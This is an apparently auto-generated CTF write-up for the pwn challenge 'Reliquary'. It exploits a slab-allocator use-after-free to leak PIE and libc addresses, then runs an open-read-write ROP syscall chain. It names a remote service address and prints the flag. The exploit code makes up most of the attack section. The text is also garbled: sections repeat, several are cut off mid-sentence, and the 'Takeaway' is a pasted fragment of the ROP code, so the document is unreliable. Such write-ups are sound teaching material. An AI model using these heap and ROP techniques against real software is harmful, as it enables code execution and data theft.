# Reliquary

- **Team:** NotSoSad
- **Category:** PWN
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** RSA, ELF / Binary RE, Heap / ROP Pwn, SAT / Z3 Solver

## Challenge Description
> Exact original challenge description: Unavailable in the recovered conversation and files. Recovered identifiers: - Challenge name: `Reliquary` (supported by the working directory

## Artifact / Resource Link
- **Repository Folder:** [artifacts/PWN/reliquary/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/PWN/reliquary)
- **Key Artifacts:** `reliquary.tar.gz`

## Challenge Overview & Key Insight
Exact original challenge description: Unavailable in the recovered conversation and files. Recovered identifiers: - Challenge name: `Reliquary` (supported by the working directory and remote executable name). - Working directory: `~/ctf/reliquary/reliquary` - Remote service: `20.207.193.56:9101` - Remote process name: `/reliquary` - Service prompt: `> the doors close.` - Points, author and exact platform category...

**Recon & Observations:** Analyzed provided PWN artifacts.

## Step-by-Step Approach / Exploit / Math
Challenge: Reliquary Category: Pwn / Binary Exploitation (inferred from the exploit) Remote: `20.207.193.56:9101` Working directory: `~/ctf/reliquary/reliquary` Status: Solved; remote service returned the flag. Platform submission/acceptance evidence was not recovered.

1. BYPASS CTF 2026 — Reliquary Solution Writeup: Challenge: Reliquary Category: Pwn / Binary Exploitation (inferred from the exploit) Remote: `20.207.193.56:9101` Working directory:...
2. Challenge Description: Exact original challenge description: Unavailable in the recovered conversation and files. Recovered identifiers: - Challenge name: `Reliquary` (supported by the working
3. Solution: #### Challenge Overview The target was a menu-driven x86-64 ELF using a custom slab allocator. A stale metadata pointer and double-free behavior allowed overlapping alloc
4. Allocator overlap: forge(1, b"A") discard(0) forge(16, p64(0) + p64(48))
5. PIE leak: leak = inspect(0, 48) meta_ptr = u64(leak[16:24]) pie = meta_ptr - 0x40e0

## Key Commands / Script
```python
# Allocator overlap
forge(1, b"A")
discard(0)
forge(16, p64(0) + p64(48))

# PIE leak
leak = inspect(0, 48)
meta_ptr = u64(leak[16:24])
pie = meta_ptr - 0x40e0

# libc leak
read_got = pie + 0x3fb8
read_addr = u64(readmem(read_got, 8))
libc.address = read_addr - libc.symbols["read"]

# Final ROP syscall sequence
q(G["ret"])
q(G["pop_rax"], 257)                    # openat
q(G["pop_rdi"], (-100) & 0xffffffffffffffff)
q(G["pop_rsi"], path_addr)
q(G["pop_rdx_r12"], 0, 0)
q(G["syscall"])
q(G["rax_to_rdi"])                    # returned file descriptor -> rdi
q(G["pop_rax"], 0)                     # read
q(G["pop_rsi"], buf_addr)
q(G["pop_rdx_r12"], 4096, 0)
q(G["syscall"])
q(G["pop_rax"], 1)                     # write
q(G["pop_rdi"], 1)
q(G["pop_rsi"], buf_addr)
q(G["pop_rdx_r12"], 4096, 0)
q(G["syscall"])
q(G["pop_rax"], 60)                    # exit
q(G["pop_rdi"], 0)
q(G["syscall"])
```

## Verified Flag
```text
BYPASS_CTF{sl4b_uaf_d3r1v3d_l34ks_orw_345b817a}
```

## Takeaway
q(G["ret"]) q(G["pop_rax"], 257) # openat q(G["pop_rdi"], (-100) & 0xffffffffffffffff) q(G["pop_rsi"], path_addr) q(G["pop_rdx_r12"], 0, 0) q(G["syscall"]) q(G["rax_to_rdi"]) # returned file descriptor -> rdi q(G["pop_rax"], 0) # read q(G["pop_rsi"],...
